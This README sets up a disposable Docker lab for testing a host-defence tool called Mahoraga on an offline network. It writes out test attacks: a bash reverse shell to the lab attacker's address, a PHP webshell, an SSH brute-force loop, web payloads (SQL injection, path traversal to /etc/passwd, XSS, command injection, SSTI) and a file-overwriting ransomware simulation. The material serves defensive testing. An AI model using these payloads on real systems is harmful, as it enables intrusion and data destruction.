# Mahoraga attack lab (victim side)

A throwaway Docker lab for watching Mahoraga block real attacks. It runs a small Linux
server (SSH + nginx) with a **read-only, locked copy of Mahoraga** inside it, on a Docker
network with **no internet access**. You attack the victim from a second plain container
and watch Mahoraga detect, kill, quarantine and ban in real time.

Everything here is disposable. Nothing touches your host: the project copy is locked
read-only at `/opt/mahoraga`, the network is `--internal` (no route off the machine), and
every attack is aimed only at the lab victim's address.

---

## What's in this folder

```
mahoraga-lab/
  README.md              <- this file
  victim/
    Dockerfile           builds the victim image
    entrypoint.sh        starts sshd + nginx, then `mahoraga run`
    config.yaml          lab config: auto-response, fast intervals, offline
    mahoraga/               <- YOU create this: a snapshot of ../../mahoraga (step 1)
```

## Requirements

- Docker (the daemon must be running; `docker info` should succeed).
- Run every command below from this `mahoraga-lab/` folder.

The lab uses these fixed addresses on a private subnet `10.77.0.0/24`:

| Host | Name | IP |
|---|---|---|
| Victim (runs Mahoraga) | `mahoraga-victim` | `10.77.0.10` |
| Attacker | `mahoraga-attacker` | `10.77.0.66` |

---

## Step 1 — Snapshot the project into the build context

The victim image bakes in a copy of Mahoraga. Take a fresh snapshot each time you change
the code:

```bash
cd mahoraga-lab
rm -rf victim/mahoraga
cp -r ../mahoraga victim/mahoraga
rm -rf victim/mahoraga/__pycache__
```

## Step 2 — Build the victim image

```bash
docker build -t mahoraga-lab-victim victim
```

## Step 3 — Create the isolated, offline network

`--internal` means containers on it can reach each other but **not the internet or your
host** — so a reverse shell can only ever "call home" to the lab attacker, never out.

```bash
docker network create --internal --subnet 10.77.0.0/24 mahoraga-lab
```

## Step 4 — Start the victim (Mahoraga running, project locked)

```bash
docker run -d --name mahoraga-victim --hostname victim \
  --network mahoraga-lab --ip 10.77.0.10 \
  --cap-add NET_ADMIN --cap-add SYS_PTRACE \
  mahoraga-lab-victim
```

- `NET_ADMIN` lets Mahoraga program the firewall (nftables) to ban attackers.
- `SYS_PTRACE` lets it read other processes' details (reverse-shell / injection checks).

Wait for it to come up, then confirm the project copy really is read-only:

```bash
# wait until the ransomware guard logs that it's armed
until docker logs mahoraga-victim 2>&1 | grep -q "Ransomware guard"; do sleep 1; done

docker exec mahoraga-victim sh -c 'touch /opt/mahoraga/mahoraga.py 2>&1' \
  && echo "WRITABLE (unexpected)" || echo "LOCKED read-only (expected)"

docker exec mahoraga-victim mahoraga status
```

Watch the live alert feed in one terminal and leave it running:

```bash
docker exec mahoraga-victim tail -F /var/log/mahoraga/events.jsonl
```

## Step 5 — Start the attacker

A plain Debian box with ordinary client tools. You type the attack commands into it;
nothing offensive is pre-baked into an image.

```bash
docker run -d --name mahoraga-attacker --hostname attacker \
  --network mahoraga-lab --ip 10.77.0.66 \
  debian:bookworm-slim sleep infinity

docker exec mahoraga-attacker sh -c \
  'apt-get update && apt-get install -y --no-install-recommends openssh-client sshpass curl socat python3'
```

Open a shell on the attacker for the attacks below:

```bash
docker exec -it mahoraga-attacker bash
```

---

## The attacks

Run each from the **attacker** shell unless it says *(on the victim)*. After each one,
watch the `tail -F` feed from step 4, or run `docker exec mahoraga-victim mahoraga events -n 5`.
`V=10.77.0.10` is the victim.

```bash
V=10.77.0.10
```

### 1. Malicious file dropped on the server (real-time file guard)

Drop a bash reverse-shell script into a watched folder over SSH. Mahoraga should vault it
and wipe the original within a second or two.

```bash
# EICAR — the standard, harmless antivirus test string
printf 'X5O!P%%@AP[4\\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*' > /tmp/eicar.com
sshpass -p 'Corr3ct-Horse-Battery' scp -o StrictHostKeyChecking=no \
  /tmp/eicar.com alice@$V:/home/alice/Downloads/eicar.com

# a reverse-shell dropper (only ever points back at the lab attacker, 10.77.0.66)
printf '#!/bin/bash\nbash -i >& /dev/tcp/10.77.0.66/4444 0>&1\n' > /tmp/update.sh
sshpass -p 'Corr3ct-Horse-Battery' scp -o StrictHostKeyChecking=no \
  /tmp/update.sh alice@$V:/home/alice/Downloads/svc-update.sh
```

Check on the victim — the files should be gone and in the vault:

```bash
docker exec mahoraga-victim sh -c 'ls /home/alice/Downloads'   # should be empty
docker exec mahoraga-victim mahoraga quarantine list
```

**Expect:** `Malicious file: ... action: moved to the vault, original wiped`. You'll also
see `SSH login: alice from 10.77.0.66 - from OUTSIDE your trusted networks`: the scp logged
in with a correct password, and Mahoraga flags successful logins from untrusted addresses by
design. That's expected here, not a false positive.

### 2. PHP webshell uploaded to the web root

```bash
printf '<?php system($_GET["cmd"]); ?>\n' > /tmp/up.php
sshpass -p 'Corr3ct-Horse-Battery' scp -o StrictHostKeyChecking=no \
  /tmp/up.php alice@$V:/tmp/up.php
sshpass -p 'Corr3ct-Horse-Battery' ssh -o StrictHostKeyChecking=no \
  alice@$V 'cp /tmp/up.php /var/www/html/up.php 2>/dev/null || true'
```

**Expect:** a `PHP webshell` detection; the file is vaulted from `/var/www` or `/tmp`.

### 3. SSH brute force (login guard → firewall ban)

Six failed logins should trip the ban and block the attacker's IP both ways.

```bash
for i in $(seq 1 6); do
  sshpass -p "wrong$i" ssh -o StrictHostKeyChecking=no -o ConnectTimeout=5 \
    -o PreferredAuthentications=password -o PubkeyAuthentication=no \
    alice@$V true 2>/dev/null
done
```

Verify the ban (run on the victim):

```bash
docker exec mahoraga-victim mahoraga bans list
docker exec mahoraga-victim nft list table inet mahoraga
```

Then confirm you're actually cut off — this should now hang/fail:

```bash
timeout 5 ssh -o StrictHostKeyChecking=no alice@$V true; echo "exit=$?"
```

**Expect:** `SSH brute-force from 10.77.0.66 ... banned`, the IP in `bans list`, and the
follow-up SSH timing out (exit 124).

**Unban before the next test.** The ban blocks the attacker both ways for an hour, so
without this, test 4's web requests would never reach nginx and you'd wrongly see no
alerts:

```bash
docker exec mahoraga-victim mahoraga bans unban 10.77.0.66
```

### 4. Web attacks (web guard → ban)

SQL injection, path traversal, XSS, command injection, SSTI — then a burst to cross the
ban threshold.

```bash
for i in $(seq 1 8); do
  curl -s --max-time 3 "http://$V/?id=1'%20OR%201=1--%20"        >/dev/null
  curl -s --max-time 3 "http://$V/../../../../etc/passwd"        >/dev/null
  curl -s --max-time 3 "http://$V/?q=<script>alert(1)</script>"  >/dev/null
  curl -s --max-time 3 "http://$V/?cmd=;cat%20/etc/passwd"       >/dev/null
  curl -s --max-time 3 "http://$V/?t=%7B%7B7*7%7D%7D"            >/dev/null
done
```

**Expect:** `Web attack from 10.77.0.66: SQL injection ...` alerts, then
`Blocked attacker 10.77.0.66`. Once the ban lands the remaining requests time out after
3 s instead of reaching nginx — that slowdown *is* the block working. Confirm, then unban
for later runs:

```bash
curl -s --max-time 3 "http://$V/" >/dev/null; echo "exit=$?"   # 28 = timed out = blocked
docker exec mahoraga-victim mahoraga bans unban 10.77.0.66
```

### 5. Ransomware (decoy files → kill + isolate)

Simulate an encryptor by overwriting files in a folder that holds an Mahoraga decoy
(`!mahoraga-canary-do-not-touch.docx`, which `*.docx` matches). *(Run on the victim, because
the "ransomware" is a local process — that's what Mahoraga watches.)*

It runs **slowly, in the background**, one file per second — like real ransomware working
through a disk. That keeps the process alive long enough for Mahoraga's 2-second check to
catch it mid-encryption:

```bash
docker exec -d mahoraga-victim sh -c '
  cd /home/alice/Documents
  for f in *.docx; do
    head -c 200000 /dev/urandom > "$f.locked"; rm -f "$f"; sleep 1
  done'
```

**Expect:** `RANSOMWARE ALERT: decoy files were modified` within a few seconds, naming the
encrypting process as `KILLED` (or as a `suspect` if it slipped away), and — per
`config.yaml` (`isolate_on: [ransomware]`) — the machine isolated. Count how many files it
got through before being stopped:

```bash
docker exec mahoraga-victim sh -c 'ls /home/alice/Documents'   # leftover .docx = files it saved
```

> If you instead run the loop in the foreground with no `sleep`, it can finish all eight
> files before the 2-second check. You'll still get the alert, but there's no live process
> left to kill, so it reports `no suspect process found` and may not isolate.

Check:

```bash
docker exec mahoraga-victim mahoraga events -n 10
docker exec mahoraga-victim mahoraga isolate status
```

### 6. Read Mahoraga's own reasoning

```bash
docker exec mahoraga-victim mahoraga decisions          # what it decided by itself, and why
docker exec mahoraga-victim mahoraga learned            # protection it wrote after studying samples
docker exec mahoraga-victim mahoraga quarantine list
# full lab report on one captured sample:
docker exec mahoraga-victim sh -c 'mahoraga quarantine list | head -1'   # grab an ID
docker exec mahoraga-victim mahoraga quarantine report <ID>
```

---

## Reset between runs

```bash
docker exec mahoraga-victim mahoraga isolate off   # if a test isolated it
docker restart mahoraga-victim
```

## Tear the lab down completely

```bash
docker rm -f mahoraga-victim mahoraga-attacker
docker network rm mahoraga-lab
docker rmi mahoraga-lab-victim        # optional: also drop the image
rm -rf victim/mahoraga                # optional: drop the baked-in snapshot
```

---

## Notes & caveats

- **The AI behaviour model is off in the lab** (`ai.enabled: false`). It needs ~24 h of
  learning your normal usage before it judges anything, which a short-lived container
  can't provide. Everything tested here is the rule-based layers. To exercise the AI,
  run Mahoraga on a real machine for a day first.
- **Some layers need real hardware and are not meaningful in a container:** USB/BadUSB,
  Wi-Fi evil-twin, Bluetooth trackers, hidden cameras, camera/mic snooping (the `spy`
  and `devices` layers — disabled in the lab config).
- **Threat-intel feeds are off** (`intel.enabled: false`) because the network is offline.
  On a real host these download botnet/criminal IP lists and malware hashes.
- The victim's `alice` password and the attacker IP are lab-only fixtures. Don't reuse
  this config anywhere real.
